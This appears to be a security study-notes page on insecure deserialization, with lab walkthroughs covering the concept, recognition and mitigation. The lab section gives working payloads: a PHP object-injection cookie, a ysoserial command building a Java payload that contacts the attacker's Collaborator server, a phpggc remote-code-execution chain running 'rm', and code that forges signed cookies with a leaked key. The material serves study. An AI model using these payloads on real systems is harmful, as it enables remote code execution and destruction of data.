[Home](../README.md) / [All topics](README.md) / Files and server

# Insecure deserialization

> **In plain words:** Rebuilding an object from untrusted data can run hidden code.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [Recognize it](#recognize-it) · [Key terms](#key-terms) · [Lab techniques](#lab-techniques) · [Mitigation](#mitigation)

## What it is

- **Serialization** turns an object into text or bytes, so it can be stored or sent.
- **Deserialization** turns it back into an object.

It becomes insecure when the app does this with data a user can change. The attacker may even send an object of a completely different type.

## Impact

- Remote code execution
- Privilege escalation
- Access to files
- Denial of service

## Recognize it

### PHP

Letters show the type and numbers show the length:

```php
$user->name = "carlos";
$user->isLoggedIn = true;
```

```text
O:4:"User":2:{s:4:"name";s:6:"carlos";s:10:"isLoggedIn";b:1;}
```

### Java

- Starts with `ac ed` in hexadecimal, or `rO0` in Base64.
- In source code, look for `readObject()`.

## Key terms

- **Magic method:** a method that runs automatically, such as Python's `__init__` or PHP's `__destruct`.
- **Gadget:** existing code in the app that helps an attacker reach a goal.
- **Gadget chain:** several gadgets linked together. The attacker controls only the data. All the code is already there.
- **Sink gadget:** the last step, where the damage happens.

A chain in a popular library, such as Apache Commons Collections, may work on any site that uses it.

## Lab techniques

### 1. Change an object

Decode the session cookie, change the value, encode it again and send it.

### 2. Change a data type

In PHP 7 and earlier, `0 == "Example string"` is true.

1. Change the username to `administrator` and its length to 13.
2. Replace the access token with the number zero:

```text
s:12:"access_token";i:0;
```

### 3. Use an existing feature

Deleting an account also deletes the avatar file listed in the cookie.

1. Send the delete request to Repeater.
2. Change the path to `/home/carlos/morale.txt` and its length to 23.
3. Send it. The file is deleted with the account.

### 4. Inject an object in PHP

1. Add `~` to a file name to read a backup copy: `/libs/CustomTemplate.php~`
2. The class deletes the file at `lock_file_path`.
3. Replace the cookie with this object, encoded:

```text
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

### 5. Java with Apache Commons

**ysoserial** builds ready-made Java payloads.

1. Check the data for `aced 0005`:

```bash
echo "DATA_TO_CHECK" | base64 -d | xxd | head
```

2. Create a payload that contacts your server:

```bash
java -jar ysoserial.jar CommonsCollections4 "ping YOUR-COLLABORATOR" | base64 -w 0
```

3. URL-encode the result, put it in the cookie and send it.
4. A request in Collaborator shows that the chain works.

Two other useful payloads:

- `URLDNS` confirms deserialization with a DNS lookup.
- `JRMPClient` makes the server open a TCP connection to an IP address.

### 6. PHP with a ready-made chain

1. Decode the cookie. It is a signed PHP object.
2. Find the secret key on the debug page under `/cgi-bin`.
3. Create the object with **phpggc**:

```bash
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

4. Sign it with the secret key:

```php
<?php
$object = "OBJECT-GENERATED-BY-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
```

5. Use the output as the session cookie.

## Mitigation

- Do not deserialize data that users can change.
- If you must, check a signature **before** deserializing.
- Prefer simple formats such as JSON.

---

Previous: [Server-side request forgery (SSRF)](32-ssrf.md) | Next: [Buffer overflow](34-buffer-overflow.md)
